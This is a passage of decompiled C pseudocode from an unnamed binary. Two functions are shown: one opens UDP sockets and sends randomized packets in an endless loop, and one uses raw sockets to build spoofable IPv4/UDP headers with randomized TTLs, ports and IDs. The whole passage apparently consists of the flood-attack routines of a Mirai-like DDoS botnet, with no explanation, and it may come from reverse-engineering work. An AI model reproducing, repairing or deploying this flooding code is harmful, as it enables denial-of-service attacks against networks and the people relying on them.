  if (pcVar10 == (char *)0x0) {
    bVar1 = false;
    local_78 = 0x200;
    local_84 = 0;
    iVar21 = 0;
    local_58 = 0;
    local_74 = 0;
    local_7c = 0;
    local_6c = 0;
  }
  else {
    iVar17 = 0;
    uVar15 = 0;
    local_58 = 0;
    pcVar7 = pcVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar7 == '\0') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_58 = FUN_0005dbe8(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_000431c0;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_58 = 0;
    }
LAB_000431c0:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x01') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            uVar15 = FUN_0005dbe8(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_00043218;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      uVar15 = 0;
    }
LAB_00043218:
    local_78 = 0x200;
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x02') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_78 = FUN_0005dbe8(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
    }
    iVar17 = 0;
    local_84 = 0;
    local_74 = 0;
    pcVar7 = pcVar10;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar7 == '\x03') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_74 = FUN_0005dbe8(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_000432d0;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_74 = 0;
    }
LAB_000432d0:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x04') {
          if (*(undefined2 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined2 *)0x0) {
            local_84 = FUN_0005dbe8(**(undefined2 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_0004332c;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      local_84 = 0;
    }
LAB_0004332c:
    bVar1 = false;
    iVar21 = 0;
    if (*(int *)(param_1 + 0x10) < 1) {
LAB_00043388:
      iVar17 = *(int *)(param_1 + 0x10);
    }
    else {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\t') {
          if (*(undefined4 **)(pcVar10 + iVar17 * 0xc + 4) != (undefined4 *)0x0) {
            iVar21 = FUN_0005dbe0(**(undefined4 **)(pcVar10 + iVar17 * 0xc + 4));
            goto LAB_00043388;
          }
          break;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
      iVar21 = 0;
      iVar17 = *(int *)(param_1 + 0x10);
    }
    if (0 < iVar17) {
      iVar5 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x05') {
          if (*(undefined4 **)(pcVar10 + iVar5 * 0xc + 4) != (undefined4 *)0x0) {
            cVar2 = FUN_0005dbe0(**(undefined4 **)(pcVar10 + iVar5 * 0xc + 4));
            bVar1 = cVar2 == '\0';
            goto LAB_00043404;
          }
          break;
        }
        iVar5 = iVar5 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (iVar17 != iVar5);
      bVar1 = false;
    }
LAB_00043404:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar17 = 0;
      pcVar7 = pcVar10;
      do {
        if (*pcVar7 == '\x06') {
          local_7c = *(uint *)(pcVar10 + iVar17 * 0xc + 8);
          local_6c = *(int *)(pcVar10 + iVar17 * 0xc + 4);
          goto joined_r0x00043bf8;
        }
        iVar17 = iVar17 + 1;
        pcVar7 = pcVar7 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar17);
    }
    local_7c = 0;
    local_6c = 0;
joined_r0x00043bf8:
    iVar17 = 0;
    if (bVar1) {
      uVar11 = local_7c;
      if (local_6c == 0) {
        uVar11 = local_78;
      }
      iVar17 = FUN_0003a1cc(uVar11 & 0xffff,local_74,local_84,local_6c,&local_34);
    }
    if (uVar15 != 0) goto LAB_00043518;
  }
  uVar18 = DAT_000872c8 ^ DAT_000872b8;
  uVar16 = DAT_000872cc ^ DAT_000872bc;
  DAT_000872c8 = uVar18 ^ DAT_000872c0 << 0x11;
  uVar19 = DAT_000872c0 ^ DAT_000872d0;
  uVar15 = DAT_000872d0 + DAT_000872b8;
  uVar11 = DAT_000872c4 ^ DAT_000872d4;
  DAT_000872bc = uVar11 ^ DAT_000872bc;
  DAT_000872d0 = uVar11 << 0xd | uVar19 >> 0x13;
  DAT_000872d4 = uVar19 << 0xd | uVar11 >> 0x13;
  DAT_000872cc = uVar16 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
  uVar15 = uVar15 & 0xffff;
  DAT_000872b8 = uVar19 ^ DAT_000872b8;
  DAT_000872c0 = uVar18 ^ DAT_000872c0;
  DAT_000872c4 = uVar16 ^ DAT_000872c4;
LAB_00043518:
  iVar13 = *(int *)(param_1 + 0xc);
  iVar5 = FUN_0005b388(iVar13,4);
  if (iVar5 == 0) {
    return;
  }
  if (0 < iVar13) {
    iVar20 = 0;
    iVar22 = 0;
    do {
      iVar13 = *(int *)(param_1 + 0x14);
      iVar12 = iVar13 + iVar20;
      if (*(char *)(iVar12 + 4) != ' ') {
        bVar6 = 0x20 - *(char *)(iVar12 + 4);
        uVar11 = FUN_0005db08(-1 << (uint)bVar6);
        uVar8 = DAT_000872c0 ^ DAT_000872d0;
        uVar14 = DAT_000872c4 ^ DAT_000872d4;
        uVar9 = DAT_000872cc ^ DAT_000872bc;
        uVar18 = DAT_000872c8 ^ DAT_000872b8;
        DAT_000872c8 = uVar18 ^ DAT_000872c0 << 0x11;
        DAT_000872d4 = uVar8 << 0xd | uVar14 >> 0x13;
        DAT_000872cc = uVar9 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
        uVar19 = *(uint *)(iVar12 + 0xc);
        uVar16 = DAT_000872d0 + DAT_000872b8;
        DAT_000872b8 = uVar8 ^ DAT_000872b8;
        DAT_000872bc = uVar14 ^ DAT_000872bc;
        DAT_000872c0 = uVar18 ^ DAT_000872c0;
        DAT_000872c4 = uVar9 ^ DAT_000872c4;
        DAT_000872d0 = uVar14 << 0xd | uVar8 >> 0x13;
        uVar16 = FUN_0005db08(uVar16 & ~(-1 << (uint)bVar6));
        uVar16 = uVar16 | uVar19 & uVar11;
        *(uint *)(iVar12 + 0xc) = uVar16;
        *(uint *)(iVar13 + iVar20) = uVar16;
      }
      uVar11 = local_58;
      if (local_58 == 0) {
        uVar8 = DAT_000872cc ^ DAT_000872bc;
        uVar18 = DAT_000872c8 ^ DAT_000872b8;
        DAT_000872c8 = uVar18 ^ DAT_000872c0 << 0x11;
        uVar19 = DAT_000872c0 ^ DAT_000872d0;
        uVar16 = DAT_000872c4 ^ DAT_000872d4;
        uVar11 = DAT_000872d0 + DAT_000872b8 & 0xffff;
        DAT_000872bc = uVar16 ^ DAT_000872bc;
        DAT_000872d0 = uVar16 << 0xd | uVar19 >> 0x13;
        DAT_000872d4 = uVar19 << 0xd | uVar16 >> 0x13;
        DAT_000872cc = uVar8 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
        DAT_000872b8 = uVar19 ^ DAT_000872b8;
        DAT_000872c0 = uVar18 ^ DAT_000872c0;
        DAT_000872c4 = uVar8 ^ DAT_000872c4;
      }
      uVar3 = FUN_0005db10(uVar11);
      *(undefined2 *)(iVar12 + 10) = uVar3;
      iVar13 = FUN_0005ddb4(2,2,0x11);
      *(int *)(iVar5 + iVar22 * 4) = iVar13;
      if (iVar13 != -1) {
        local_48 = CONCAT62(local_48._2_6_,2);
        if (uVar15 == 0) {
          uVar16 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar16 ^ DAT_000872c0 << 0x11;
          uVar19 = DAT_000872cc ^ DAT_000872bc;
          uVar18 = DAT_000872c0 ^ DAT_000872d0;
          uVar11 = DAT_000872c4 ^ DAT_000872d4;
          DAT_000872bc = uVar11 ^ DAT_000872bc;
          DAT_000872d4 = uVar18 << 0xd | uVar11 >> 0x13;
          DAT_000872cc = uVar19 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          sVar4 = (short)DAT_000872d0 + (short)DAT_000872b8;
          DAT_000872b8 = uVar18 ^ DAT_000872b8;
          DAT_000872c0 = uVar16 ^ DAT_000872c0;
          DAT_000872c4 = uVar19 ^ DAT_000872c4;
          DAT_000872d0 = uVar11 << 0xd | uVar18 >> 0x13;
        }
        else {
          sVar4 = FUN_0005db10();
        }
        local_48 = (ulonglong)CONCAT22(sVar4,(undefined2)local_48);
        FUN_0005da20(iVar13,&local_48,0x10);
        FUN_0005da54(iVar13,iVar12 + 8);
      }
      iVar20 = iVar20 + 0x18;
      iVar22 = iVar22 + 1;
      iVar13 = *(int *)(param_1 + 0xc);
    } while (iVar22 < iVar13);
  }
  if (local_6c == 0) {
    local_7c = local_78;
  }
  local_7c = local_7c & 0xffff;
  uVar15 = local_74;
  if (local_84 == 0) {
    uVar15 = local_7c;
  }
  if (local_74 == 0) {
    uVar15 = local_7c;
  }
  do {
    if (0 < iVar13) {
      iVar20 = 0;
      do {
        while (bVar1) {
          FUN_0005dc50(*(undefined4 *)(iVar5 + iVar20 * 4),iVar17,local_34);
          iVar13 = *(int *)(param_1 + 0xc);
          iVar20 = iVar20 + 1;
          if (iVar13 <= iVar20) goto LAB_00043bb4;
        }
        if (local_6c == 0) {
          uVar11 = uVar15;
          if (local_74 != 0 && local_74 < local_84) {
            uVar19 = DAT_000872cc ^ DAT_000872bc;
            uVar16 = DAT_000872c8 ^ DAT_000872b8;
            DAT_000872c8 = uVar16 ^ DAT_000872c0 << 0x11;
            uVar18 = DAT_000872c0 ^ DAT_000872d0;
            bVar23 = CARRY4(DAT_000872d0,DAT_000872b8);
            iVar13 = DAT_000872d0 + DAT_000872b8;
            uVar11 = DAT_000872c4 ^ DAT_000872d4;
            DAT_000872cc = uVar19 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            DAT_000872d0 = uVar11 << 0xd | uVar18 >> 0x13;
            iVar17 = DAT_000872d4 + DAT_000872bc;
            DAT_000872d4 = uVar18 << 0xd | uVar11 >> 0x13;
            DAT_000872b8 = uVar18 ^ DAT_000872b8;
            DAT_000872bc = uVar11 ^ DAT_000872bc;
            DAT_000872c0 = uVar16 ^ DAT_000872c0;
            DAT_000872c4 = uVar19 ^ DAT_000872c4;
            FUN_00037550(iVar13,iVar17 + (uint)bVar23,(local_84 - local_74) + 1,
                         (uint)(0xfffffffe < local_84 - local_74) - (uint)(local_84 < local_74));
            uVar11 = extraout_r2 + local_74;
          }
          local_34 = uVar11;
          iVar17 = thunk_FUN_0005c234(uVar11);
          if (iVar17 == 0) {
            iVar17 = 0;
          }
          else {
            uVar16 = 0;
            if (uVar11 < 8) {
              if (uVar11 != 0) {
LAB_00043ac8:
                uVar18 = DAT_000872c8 ^ DAT_000872b8;
                uVar9 = DAT_000872c0 ^ DAT_000872d0;
                DAT_000872c8 = uVar18 ^ DAT_000872c0 << 0x11;
                uVar19 = DAT_000872cc ^ DAT_000872bc;
                DAT_000872cc = uVar19 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                uVar8 = DAT_000872c4 ^ DAT_000872d4;
                local_30 = DAT_000872d0 + DAT_000872b8;
                local_2c = DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                DAT_000872b8 = uVar9 ^ DAT_000872b8;
                DAT_000872bc = uVar8 ^ DAT_000872bc;
                DAT_000872c0 = uVar18 ^ DAT_000872c0;
                DAT_000872c4 = uVar19 ^ DAT_000872c4;
                DAT_000872d0 = uVar8 << 0xd | uVar9 >> 0x13;
                DAT_000872d4 = uVar9 << 0xd | uVar8 >> 0x13;
                FUN_00036ff0(iVar17 + uVar16,&local_30,uVar11 - uVar16);
              }
            }
            else {
              do {
                uVar19 = DAT_000872cc ^ DAT_000872bc;
                uVar8 = DAT_000872c4 ^ DAT_000872d4;
                *(int *)(iVar17 + uVar16) = DAT_000872d0 + DAT_000872b8;
                iVar13 = DAT_000872d4 + DAT_000872bc;
                DAT_000872bc = uVar8 ^ DAT_000872bc;
                ((int *)(iVar17 + uVar16))[1] = iVar13 + (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                uVar18 = DAT_000872c4 << 0x11;
                DAT_000872c4 = uVar19 ^ DAT_000872c4;
                DAT_000872cc = uVar19 ^ (uVar18 | DAT_000872c0 >> 0xf);
                uVar19 = DAT_000872c0 ^ DAT_000872d0;
                DAT_000872d4 = uVar19 << 0xd | uVar8 >> 0x13;
                DAT_000872d0 = uVar8 << 0xd | uVar19 >> 0x13;
                uVar18 = DAT_000872c8 ^ DAT_000872b8;
                DAT_000872b8 = uVar19 ^ DAT_000872b8;
                DAT_000872c8 = uVar18 ^ DAT_000872c0 << 0x11;
                DAT_000872c0 = uVar18 ^ DAT_000872c0;
                uVar18 = uVar16 + 0x10;
                uVar16 = uVar16 + 8;
              } while (uVar18 <= uVar11);
              if (uVar16 < uVar11) goto LAB_00043ac8;
            }
          }
        }
        else {
          local_34 = local_7c;
          iVar17 = thunk_FUN_0005c234(local_7c);
          if (iVar17 == 0) {
            iVar17 = 0;
          }
          else {
            FUN_00036ff0(iVar17,local_6c,local_7c);
          }
        }
        FUN_0005dc50(*(undefined4 *)(iVar5 + iVar20 * 4),iVar17,local_34);
        thunk_FUN_0005b784(iVar17);
        iVar13 = *(int *)(param_1 + 0xc);
        iVar20 = iVar20 + 1;
      } while (iVar20 < iVar13);
    }
LAB_00043bb4:
    if (iVar21 != 0) {
      FUN_00063a98();
      iVar13 = *(int *)(param_1 + 0xc);
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00043c00 @ 00043c00
// ---------------------------------------------------------

void FUN_00043c00(int param_1)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  ushort uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  undefined1 *puVar10;
  uint uVar11;
  undefined4 uVar12;
  undefined2 *puVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  byte bVar23;
  int iVar24;
  char *pcVar25;
  uint uVar26;
  uint uVar27;
  undefined1 uVar28;
  int iVar29;
  uint uVar30;
  char cVar31;
  char *pcVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  ushort *puVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  undefined4 uVar40;
  uint uVar41;
  uint uVar42;
  uint uVar43;
  ushort *puVar44;
  uint uVar45;
  bool bVar46;
  undefined1 auVar47 [16];
  undefined8 uVar48;
  uint local_68;
  uint local_60;
  uint local_5c;
  uint local_58;
  uint local_44;
  uint local_40;
  undefined4 local_3c;
  
  iVar7 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  pcVar32 = *(char **)(param_1 + 0x18);
  if (pcVar32 == (char *)0x0) {
    iVar24 = 0;
    local_68 = 0;
    local_60 = 0;
  }
  else {
    iVar24 = 0;
    local_68 = 0;
    local_60 = 0;
    pcVar25 = pcVar32;
    if (0 < *(int *)(param_1 + 0x10)) {
      do {
        if (*pcVar25 == '\0') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_60 = FUN_0005dbe8(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043ca4;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_60 = 0;
    }
LAB_00043ca4:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar24 = 0;
      pcVar25 = pcVar32;
      do {
        if (*pcVar25 == '\x01') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            local_68 = FUN_0005dbe8(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043cfc;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
      local_68 = 0;
    }
LAB_00043cfc:
    if (0 < *(int *)(param_1 + 0x10)) {
      iVar24 = 0;
      pcVar25 = pcVar32;
      do {
        if (*pcVar25 == '\t') {
          if (*(undefined2 **)(pcVar32 + iVar24 * 0xc + 4) != (undefined2 *)0x0) {
            iVar24 = FUN_0005dbe8(**(undefined2 **)(pcVar32 + iVar24 * 0xc + 4));
            goto LAB_00043d54;
          }
          break;
        }
        iVar24 = iVar24 + 1;
        pcVar25 = pcVar25 + 0xc;
      } while (*(int *)(param_1 + 0x10) != iVar24);
    }
    iVar24 = 0;
  }
LAB_00043d54:
  iVar8 = FUN_0005ddb4(2,3,0x11);
  if (iVar8 != -1) {
    local_3c = 1;
    iVar9 = FUN_0005dcb4(iVar8,0,3,&local_3c,4);
    if (iVar9 != -1) {
      iVar9 = *(int *)(param_1 + 0xc);
      uVar1 = DAT_00015660;
      uVar2 = DAT_00015658;
      if (0 < iVar9) {
        uVar3 = FUN_0005db10(0x1c);
        uVar4 = FUN_0005db10(0xffff);
        uVar43 = 0;
        uVar41 = 0;
        do {
          puVar10 = (undefined1 *)FUN_0005b388(0x5e6,1);
          *(undefined1 **)(iVar7 + uVar43 * 4) = puVar10;
          *(undefined2 *)(puVar10 + 4) = uVar4;
          *(undefined2 *)(puVar10 + 2) = uVar3;
          puVar10[1] = 0;
          puVar10[9] = 0x11;
          *puVar10 = 0x45;
          uVar39 = DAT_000872c0 ^ DAT_000872d0;
          uVar37 = DAT_000872c4 ^ DAT_000872d4;
          uVar33 = DAT_000872c8 ^ DAT_000872b8;
          uVar11 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872c8 = uVar33 ^ DAT_000872c0 << 0x11;
          DAT_000872d4 = uVar39 << 0xd | uVar37 >> 0x13;
          DAT_000872cc = uVar11 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          uVar28 = 0x80;
          if ((DAT_000872d0 + DAT_000872b8 & 1) == 0) {
            uVar28 = 0x40;
          }
          DAT_000872b8 = uVar39 ^ DAT_000872b8;
          DAT_000872bc = uVar37 ^ DAT_000872bc;
          DAT_000872c0 = uVar33 ^ DAT_000872c0;
          DAT_000872c4 = uVar11 ^ DAT_000872c4;
          DAT_000872d0 = uVar37 << 0xd | uVar39 >> 0x13;
          puVar10[8] = uVar28;
          uVar12 = FUN_00052090();
          *(undefined4 *)(puVar10 + 0xc) = uVar12;
          *(undefined4 *)(puVar10 + 0x10) =
               *(undefined4 *)(*(int *)(param_1 + 0x14) + uVar43 * 0x18);
          uVar43 = local_68;
          if (local_68 == 0) {
            uVar33 = DAT_000872c8 ^ DAT_000872b8;
            uVar39 = DAT_000872cc ^ DAT_000872bc;
            DAT_000872c8 = uVar33 ^ DAT_000872c0 << 0x11;
            uVar37 = DAT_000872c0 ^ DAT_000872d0;
            uVar43 = DAT_000872d0 + DAT_000872b8 + 1;
            uVar11 = DAT_000872c4 ^ DAT_000872d4;
            DAT_000872bc = uVar11 ^ DAT_000872bc;
            DAT_000872d0 = uVar11 << 0xd | uVar37 >> 0x13;
            DAT_000872d4 = uVar37 << 0xd | uVar11 >> 0x13;
            DAT_000872cc = uVar39 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            DAT_000872b8 = uVar37 ^ DAT_000872b8;
            DAT_000872c0 = uVar33 ^ DAT_000872c0;
            DAT_000872c4 = uVar39 ^ DAT_000872c4;
          }
          uVar5 = FUN_0005db10(uVar43 & 0xffff);
          *(undefined2 *)(puVar10 + 0x14) = uVar5;
          uVar43 = local_60;
          if (local_60 == 0) {
            uVar33 = DAT_000872c8 ^ DAT_000872b8;
            uVar39 = DAT_000872cc ^ DAT_000872bc;
            DAT_000872c8 = uVar33 ^ DAT_000872c0 << 0x11;
            uVar37 = DAT_000872c0 ^ DAT_000872d0;
            uVar43 = DAT_000872d0 + DAT_000872b8 + 1;
            uVar11 = DAT_000872c4 ^ DAT_000872d4;
            DAT_000872bc = uVar11 ^ DAT_000872bc;
            DAT_000872d0 = uVar11 << 0xd | uVar37 >> 0x13;
            DAT_000872d4 = uVar37 << 0xd | uVar11 >> 0x13;
            DAT_000872cc = uVar39 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            DAT_000872b8 = uVar37 ^ DAT_000872b8;
            DAT_000872c0 = uVar33 ^ DAT_000872c0;
            DAT_000872c4 = uVar39 ^ DAT_000872c4;
          }
          uVar5 = FUN_0005db10(uVar43 & 0xffff);
          *(undefined2 *)(puVar10 + 0x16) = uVar5;
          uVar5 = FUN_0005db10(8);
          uVar41 = uVar41 + 1;
          iVar9 = *(int *)(param_1 + 0xc);
          *(undefined2 *)(puVar10 + 0x18) = uVar5;
          uVar43 = uVar41 & 0xff;
          uVar1 = DAT_00015660;
          uVar2 = DAT_00015658;
        } while ((int)uVar43 < iVar9);
      }
      do {
        if (0 < iVar9) {
          uVar43 = 0;
          uVar41 = 0;
          do {
            uVar27 = DAT_000872d0;
            uVar34 = DAT_000872c8;
            uVar39 = DAT_000872c4;
            uVar11 = DAT_000872c0;
            uVar37 = DAT_000872bc;
            uVar33 = DAT_000872b8;
            puVar13 = *(undefined2 **)(iVar7 + uVar43 * 4);
            iVar9 = *(int *)(param_1 + 0x14);
            iVar29 = iVar9 + uVar43 * 0x18;
            local_44 = DAT_000872cc;
            local_40 = DAT_000872c8;
            if (*(char *)(iVar29 + 4) == ' ') {
              local_5c = DAT_000872c4;
              local_58 = DAT_000872bc;
              uVar30 = DAT_000872b8;
              uVar26 = DAT_000872d0;
              uVar38 = DAT_000872d4;
            }
            else {
              local_58 = DAT_000872c4 ^ DAT_000872d4;
              local_5c = DAT_000872cc ^ DAT_000872bc;
              uVar30 = DAT_000872c0 ^ DAT_000872d0;
              local_44 = local_5c ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              uVar26 = local_58 << 0xd | uVar30 >> 0x13;
              uVar38 = uVar30 << 0xd | local_58 >> 0x13;
              bVar23 = 0x20 - *(char *)(iVar29 + 4);
              uVar35 = FUN_0005db08(-1 << (uint)bVar23);
              local_58 = local_58 ^ uVar37;
              uVar30 = uVar30 ^ uVar33;
              local_40 = uVar34 ^ uVar33 ^ uVar11 << 0x11;
              uVar11 = uVar34 ^ uVar33 ^ uVar11;
              local_5c = local_5c ^ uVar39;
              uVar37 = *(uint *)(iVar29 + 0xc);
              DAT_000872b8 = uVar30;
              DAT_000872bc = local_58;
              DAT_000872c0 = uVar11;
              DAT_000872c4 = local_5c;
              DAT_000872c8 = local_40;
              DAT_000872cc = local_44;
              DAT_000872d0 = uVar26;
              DAT_000872d4 = uVar38;
              uVar33 = FUN_0005db08(uVar27 + uVar33 & ~(-1 << (uint)bVar23));
              uVar33 = uVar33 | uVar37 & uVar35;
              *(uint *)(iVar29 + 0xc) = uVar33;
              *(uint *)(iVar9 + uVar43 * 0x18) = uVar33;
            }
            puVar44 = puVar13 + 10;
            if (local_68 == 0) {
              uVar6 = FUN_0005db10(uVar26 + uVar30 + 1 & 0xffff);
              uVar39 = local_5c ^ uVar38;
              *puVar44 = uVar6;
              uVar37 = local_44 ^ local_58;
              local_44 = uVar37 ^ (local_5c << 0x11 | uVar11 >> 0xf);
              uVar33 = uVar11 ^ uVar26;
              local_58 = uVar39 ^ local_58;
              local_5c = uVar37 ^ local_5c;
              uVar38 = uVar33 << 0xd | uVar39 >> 0x13;
              uVar26 = uVar39 << 0xd | uVar33 >> 0x13;
              uVar37 = local_40 ^ uVar30;
              local_40 = uVar37 ^ uVar11 << 0x11;
              uVar11 = uVar37 ^ uVar11;
              uVar30 = uVar33 ^ uVar30;
            }
            if (local_60 == 0) {
              uVar3 = FUN_0005db10(uVar26 + uVar30 + 1 & 0xffff);
              uVar39 = local_5c ^ uVar38;
              puVar13[0xb] = uVar3;
              uVar37 = local_44 ^ local_58;
              local_44 = uVar37 ^ (local_5c << 0x11 | uVar11 >> 0xf);
              uVar33 = uVar11 ^ uVar26;
              local_58 = uVar39 ^ local_58;
              local_5c = uVar37 ^ local_5c;
              uVar38 = uVar33 << 0xd | uVar39 >> 0x13;
              uVar26 = uVar39 << 0xd | uVar33 >> 0x13;
              uVar37 = local_40 ^ uVar30;
              local_40 = uVar37 ^ uVar11 << 0x11;
              uVar11 = uVar37 ^ uVar11;
              uVar30 = uVar33 ^ uVar30;
            }
            uVar33 = uVar38 + local_58 + (uint)CARRY4(uVar26,uVar30);
            uVar3 = FUN_0005db10((uVar26 + uVar30 + uVar33 + (uint)CARRY4(uVar26 + uVar30,uVar33)) %
                                 0xffff);
            uVar26 = uVar11 ^ uVar26;
            puVar13[2] = uVar3;
            uVar33 = uVar26 ^ uVar30;
            uVar28 = 0x80;
            if ((uVar33 + (uVar26 >> 0x13) & 1) == 0) {
              uVar28 = 0x40;
            }
            *(undefined1 *)(puVar13 + 4) = uVar28;
            uVar45 = local_40 ^ uVar30 ^ uVar11 << 0x11 ^ uVar33;
            uVar38 = local_5c ^ uVar38;
            uVar34 = local_44 ^ local_58 ^ local_5c;
            uVar37 = local_44 ^ local_58 ^ (local_5c << 0x11 | uVar11 >> 0xf) ^ uVar38 ^ local_58;
            uVar11 = local_40 ^ uVar30 ^ uVar11;
            uVar39 = uVar37 ^ uVar34;
            uVar30 = uVar45 ^ uVar11;
            uVar35 = uVar34 ^ (uVar26 << 0xd | uVar38 >> 0x13);
            uVar27 = uVar11 ^ (uVar38 << 0xd | uVar26 >> 0x13);
            uVar42 = uVar35 ^ uVar38 ^ local_58;
            uVar37 = uVar37 ^ (uVar34 << 0x11 | uVar11 >> 0xf) ^ uVar42;
            uVar34 = uVar37 ^ (uVar39 << 0x11 | uVar30 >> 0xf);
            uVar26 = uVar39 ^ (uVar27 << 0xd | uVar35 >> 0x13);
            uVar38 = uVar30 ^ (uVar35 << 0xd | uVar27 >> 0x13);
            uVar37 = uVar37 ^ uVar39;
            uVar33 = uVar27 ^ uVar33;
            uVar39 = uVar38 << 0xd | uVar26 >> 0x13;
            uVar11 = uVar45 ^ uVar11 << 0x11 ^ uVar33;
            uVar45 = uVar11 ^ uVar30;
            uVar35 = uVar26 << 0xd | uVar38 >> 0x13;
            uVar38 = uVar38 ^ uVar33;
            uVar26 = uVar26 ^ uVar42;
            uVar11 = uVar11 ^ uVar30 << 0x11 ^ uVar38;
            uVar30 = uVar45 ^ uVar35;
            if ((uVar33 + (uVar27 >> 0x13) & 1) == 0) {
              DAT_000872c8 = uVar11 ^ uVar45 << 0x11;
              DAT_000872b8 = uVar30 ^ uVar38;
              DAT_000872c0 = uVar11 ^ uVar45;
              uVar34 = uVar34 ^ uVar26;
              DAT_000872cc = uVar34 ^ (uVar37 << 0x11 | uVar45 >> 0xf);
              uVar11 = uVar37 ^ uVar39;
              DAT_000872d4 = uVar30 << 0xd | uVar11 >> 0x13;
              DAT_000872bc = uVar11 ^ uVar26;
              DAT_000872d0 = uVar11 << 0xd | uVar30 >> 0x13;
              DAT_000872c4 = uVar34 ^ uVar37;
              *(undefined8 *)((int)puVar13 + 0x1d) = uVar2;
              *(undefined8 *)((int)puVar13 + 0x25) = uVar1;
              *(undefined1 *)(puVar13 + 0xe) = 5;
              uVar11 = uVar39 + uVar26 + (uint)CARRY4(uVar35,uVar38);
              uVar33 = uVar35 + uVar38 >> 1 | uVar11 * -0x80000000;
              uVar11 = uVar11 >> 1;
              uVar11 = uVar33 + uVar11 + (uint)CARRY4(uVar33,uVar11);
              uVar40 = 0x1b;
              uVar28 = 0;
              cVar31 = ((byte)(uVar35 + uVar38) & 1 |
                       ((char)uVar11 -
                       (((byte)((ulonglong)uVar11 * 0xaaaaaaab >> 0x20) & 0xfe) + (char)(uVar11 / 3)
                       )) * '\x02') + 6;
              uVar12 = 0x2f;
            }
            else {
              uVar33 = FUN_0005db08(*(undefined4 *)(iVar9 + uVar43 * 0x18));
              uVar34 = uVar34 ^ uVar26;
              DAT_000872c4 = uVar34 ^ uVar37;
              uVar27 = uVar37 ^ uVar39;
              DAT_000872c0 = uVar11 ^ uVar45;
              DAT_000872d4 = uVar30 << 0xd | uVar27 >> 0x13;
              DAT_000872d0 = uVar27 << 0xd | uVar30 >> 0x13;
              DAT_000872cc = uVar34 ^ (uVar37 << 0x11 | uVar45 >> 0xf);
              DAT_000872b8 = uVar30 ^ uVar38;
